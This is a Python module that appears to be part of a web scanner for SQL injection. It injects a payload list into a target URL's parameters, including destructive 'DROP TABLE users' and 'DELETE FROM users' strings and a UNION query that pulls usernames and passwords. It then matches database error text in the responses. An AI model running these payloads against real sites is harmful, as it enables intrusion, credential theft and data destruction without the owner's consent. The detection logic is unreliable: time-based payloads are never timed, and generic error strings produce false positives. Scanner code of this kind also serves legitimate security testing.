import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import re
import time

# Comprehensive SQL Injection payloads for higher detection accuracy
SQL_PAYLOADS = [
    # Basic syntax errors
    "'",
    '"',
    
    # Logical operators
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "1 OR 1=1",
    "1' OR '1' = '1",
    
    # Comments
    "'--",
    "\"--",
    "'#",
    "\" #",
    
    # Time-based blind SQL injection
    "' AND SLEEP(5)--",
    "' AND BENCHMARK(5000000,MD5('A'))--",
    "' WAITFOR DELAY '0:0:5'--",
    
    # Union-based
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    
    # Boolean-based blind
    "' AND '1'='1",
    "' AND '1'='2",
    
    # Advanced payloads
    "'); DROP TABLE users;--",
    "1'; DELETE FROM users WHERE '1'='1",
    "admin' UNION ALL SELECT NULL, username, password FROM users--",
]

SQL_ERRORS = [
    # MySQL errors
    "you have an error in your sql syntax",
    "warning: mysql",
    "mysql_fetch",
    "on line",
    
    # SQL Server / MS-SQL
    "unclosed quotation mark after the character string",
    "quoted string not properly terminated",
    "syntax error near",
    
    # PostgreSQL
    "pg_query()",
    "pgsql_fetch",
    "syntax error",
    
    # Oracle
    "oracle error",
    "ora-",
    
    # Generic SQL errors
    "sql syntax",
    "sql error",
    "sqlstate",
    "statement timeout",
    "prepared statement",
]

def _send_get(url, timeout=10):
    """Send GET request with timeout"""
    return requests.get(
        url, 
        timeout=timeout, 
        verify=False,
        allow_redirects=False
    )

def _send_post(url, data, timeout=10):
    """Send POST request with timeout"""
    return requests.post(
        url, 
        data=data, 
        timeout=timeout, 
        verify=False,
        allow_redirects=False
    )

def check_sqli(url, params, method="GET"):
    """
    Check for SQL Injection vulnerabilities
    
    Args:
        url: Target URL
        params: List of parameter names to test
        method: HTTP method (GET or POST)
    
    Returns:
        List of findings (each finding is a dict with vulnerability details)
    """
    findings = []
    tested_params = set()
    
    for param in params:
        if param in tested_params:
            continue
        tested_params.add(param)
        
        found_vuln = False
        
        for payload in SQL_PAYLOADS:
            if found_vuln:
                break
            
            try:
                if method.upper() == "GET":
                    parsed = urlparse(url)
                    qs = parse_qs(parsed.query, keep_blank_values=True)
                    
                    # Only test params that are already in the query string
                    if param not in qs:
                        continue
                    
                    # Inject payload
                    qs[param] = [qs[param][0] + payload if qs[param] else payload]
                    new_query = urlencode(qs, doseq=True)
                    new_url = urlunparse(parsed._replace(query=new_query))
                    
                    resp = _send_get(new_url)
                    attack_url = new_url
                    
                else:  # POST
                    data = {p: "test" for p in params}
                    data[param] = data[param] + payload if data.get(param) else payload
                    resp = _send_post(url, data)
                    attack_url = url
                
                # Check for SQL error messages
                body = resp.text.lower()
                
                # Check for error patterns
                for error in SQL_ERRORS:
                    if error.lower() in body:
                        findings.append({
                            "type": "SQL Injection",
                            "url": url,
                            "attack_url": attack_url,
                            "param": param,
                            "payload": payload,
                            "evidence": f"Database error detected: '{error}' found in response",
                            "response_snippet": resp.text[max(0, resp.text.lower().find(error)-50):min(len(resp.text), resp.text.lower().find(error)+100)],
                            "http_code": resp.status_code,
                            "found_error": error,
                        })
                        found_vuln = True
                        break
                        
            except requests.exceptions.Timeout:
                continue
            except requests.exceptions.RequestException:
                continue
            except Exception as e:
                print(f"[!] Error testing {param}: {type(e).__name__}")
                continue
    
    return findings
